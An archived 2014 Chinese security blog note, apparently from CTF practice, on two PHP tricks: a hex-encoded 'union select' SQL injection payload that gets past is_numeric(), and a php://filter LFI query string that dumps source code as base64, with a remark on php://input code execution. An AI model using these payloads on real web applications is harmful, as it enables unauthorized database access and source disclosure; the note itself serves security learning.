---
title: is_numeric() & php://filter
author: Chu
blog_name: Chu's BLoG
blog_url: https://sh3ll.me/
source_url: https://sh3ll.me/posts/php-is-numeric-filter
published_at: '2014-03-14'
archived_at: '2026-12-29'
category: 99-uncategorized
tags:
- Chu
- 网络安全
- 编程开发
summary: Chu 的博客
license: 版权归原作者所有
content_hash: sha256:c37e261b8528da098c24a7d2e667650a4fea2b0d489ee38168a26034bc91c6d7
---

> **原文标题**：is_numeric() & php://filter
> **作者 / 博客**：Chu（[Chu's BLoG](https://sh3ll.me/)）
> **原文链接**：<https://sh3ll.me/posts/php-is-numeric-filter>
> **发布日期**：2014-03-14 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

发布时间: 2014-03-14 20:46
更新时间: 2014-03-14 20:46

## is_numeric()

可通过 16 进制或 2 进制编码绕过，导致二次注入。 如 hackyou2014 CTF web100 中可通过构造

```
-1 union select user() ==> 0x2d3120756e696f6e2073656c65637420757365722829
```

进行注入。

## php://filter, php://input, data URL schema 让 LFI 发挥更大作用

php://filter 可用来读取文件源码：

```
?page=php://filter/read=convert.base64-encode/resource=index.php
```

php://input，data URL schema 可用来执行 php 代码，但是要求 allow_url_include 为 On（默认为 Off），有些鸡肋。

## References

- <http://drops.wooyun.org/tips/870>
- <http://www.91ri.org/7469.html>
